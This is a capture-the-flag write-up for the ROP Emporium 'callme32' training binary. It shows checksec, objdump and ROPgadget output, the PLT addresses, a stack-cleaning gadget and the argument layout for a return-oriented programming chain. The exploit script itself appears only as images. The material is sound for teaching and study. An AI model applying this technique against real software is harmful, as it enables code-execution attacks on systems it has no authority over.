## Binary information

- `./callme32`
```
└─$ ./callme32 
callme by ROP Emporium
x86

Hope you read the instructions...

> 
```
- `file`
```
└─$ file callme32
callme32: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=3ca5cba17bcd8926f0cda98986ef619c55023b6d, not stripped
```
- `pwn checksec`
```
└─$ pwn checksec callme32
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    RUNPATH:    b'.'
    Stripped:   No
```
- `objdump` the `<usefulFunction>` was presented, which call `callme_one` `callme_two` and `callme_three` so these three functions will exist in plt entry. 
```
080484f0 <callme_one@plt>:
08048550 <callme_two@plt>:
080484e0 <callme_three@plt>:

0804874f <usefulFunction>:
...
 804875e:       e8 7d fd ff ff          call   80484e0 <callme_three@plt>
...
 804876f:       e8 dc fd ff ff          call   8048550 <callme_two@plt>
...
 8048780:       e8 6b fd ff ff          call   80484f0 <callme_one@plt>
...
```
The important components for rop chain:
- `080484f0` : callme_one
- `08048550` : callme_two
- `080484e0` : callme_three

## Exploit
From the challenge instruction, we have to set `first arg = 0xdeadbeef`, `second arg = 0xcafebabe` and `third arg = 0xd00df00d`and call `callme_one`, `callme_two` and `callme_three` in order. These arguments will be placed on the stack according to x86 calling convention.

We have to call those function in order with three arguments so it was needed to clear the previos argument of previous function before call the next one. From this reason, our rop chain need another gadget.

`ROPgadget`
```
└─$ ROPgadget --binary ./callme32 | grep "pop"
...
0x080487f9 : pop esi ; pop edi ; pop ebp ; ret
...
```

Sending the payload, the stack looks like this.

![stack](./images/stack.jpg)

Here is the result after run python script.

![result](./images/result.png)